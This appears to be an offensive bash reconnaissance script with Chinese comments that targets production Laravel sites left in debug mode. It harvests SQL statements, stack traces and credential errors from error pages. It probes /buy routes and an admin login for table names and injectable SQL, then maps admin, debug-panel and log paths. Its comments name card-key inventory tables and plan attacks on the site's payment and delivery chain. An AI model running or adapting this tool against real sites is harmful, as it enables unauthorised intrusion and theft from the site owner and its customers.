#!/usr/bin/env bash
# laravel_debug_leak_probe.sh —— 生产 Laravel debug 未关的信息泄露确认与情报抽取（只读，单发，低噪音）
# 用法: ./laravel_debug_leak_probe.sh https://<TARGET>
set -u
BASE="${1:?usage: $0 https://TARGET}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
OUT="./laravel_debug_$(echo "$BASE" | tr -c 'A-Za-z0-9' '_').html"

echo "[*] 1) 抓首页（单发）: $BASE/"
code=$(curl -sk --max-time 20 -A "$UA" -D ./hdr.txt -o "$OUT" -w '%{http_code}' "$BASE/")
echo " HTTP $code size=$(wc -c < "$OUT")B"

echo "[*] 2) 框架/调试判据"
grep -qiE 'Illuminate\\\\|Whoops|Ignition|laravel' "$OUT" && echo " [hit] Laravel 错误页特征" || echo " [miss] 无 Laravel 错误页特征"
grep -qiE 'vendor/laravel/framework/src' "$OUT" && echo " [hit] 框架源码绝对路径 -> debug 开启" || echo " [miss] 无源码路径"
grep -qiE '#[0-9]+ /.*\.php\([0-9]+\)' "$OUT" && echo " [hit] 完整调用栈" || echo " [miss] 无调用栈"
grep -qi 'Set-Cookie' ./hdr.txt && echo " [hint] 响应含 Set-Cookie，看 XSRF-TOKEN / *_session 佐证 Laravel"

echo "[*] 3) 情报抽取"
sed 's/&#96;/`/g' "$OUT" \
 | grep -oE 'SQLSTATE\[[^]]+\][^<]{0,200}|SQL: [^<]{0,400}|Access denied for user [^ ]+@[^ ]+ \(using password: XXXXXXXX)|in file /[^ ]+\.php on line [0-9]+|#[0-9]+ /[^ ]+\.php\([0-9]+\)' \
 | sed 's/^/ /' | sort -u | head -80

echo "[*] 3.5) 换业务入口继续问表结构（细节类路由 / 畸形参数 / 后台登录各一发）"
for u in "/buy/1" "/buy/abc"; do
 printf ' %-12s' "$u"
 curl -sk --max-time 15 -A "$UA" "$BASE$u" \
 | grep -oE 'SQL: [^<]{0,300}|[A-Za-z\\]+::[a-z_]+\(\) must be of the type [a-z]+, [a-z]+ given' | head -3 | sed 's/^/ /'
done
printf ' %-12s' "/admin/auth/login"
curl -sk --max-time 15 -A "$UA" -X POST -d 'username=admin' "$BASE/admin/auth/login" \
 | grep -oE 'SQL: [^<]{0,300}|Argument [0-9] passed[^<]{0,120}' | head -3 | sed 's/^/ /'
# 判读: /buy/{id} 的子查询暴露库存/卡密表；/buy/abc 报 must be of the type int = 该路由注入面被强转堵死；
# /admin/auth/login 报 select * from admin_users where username = admin limit 1 = 管理员表名 + 该处为拼接 SQL（待 DB 可用时重测）

echo "[*] 4) 后台/调试面板路径测绘"
for p in /admin /administrator /manage /backend /login /install /api /horizon /telescope /_ignition/health-check /storage/logs/laravel.log; do
 printf ' %-30s' "$p"
 curl -sk -o /dev/null --max-time 10 -A "$UA" -w '%{http_code} %{size_download}B\n' "$BASE$p"
done

echo "[*] 5) 结论口径"
echo " 成立: 500 + Illuminate/Whoops 字样 + vendor 源码绝对路径（三者同时）"
echo " 不成立: 200 正常页 / 500 但仅通用错误页（debug 已关）-> 直接收手"
echo " 注意: 若 SQLSTATE[1045]/using password: XXXXXXXX DB，业务链路（下单/支付回调/发货）全不可用，"
echo " 表结构只能当离线情报；打资金链路需先解决 DB 连接，否则如实记「未成功」"
echo " 原始响应已落盘: $OUT"
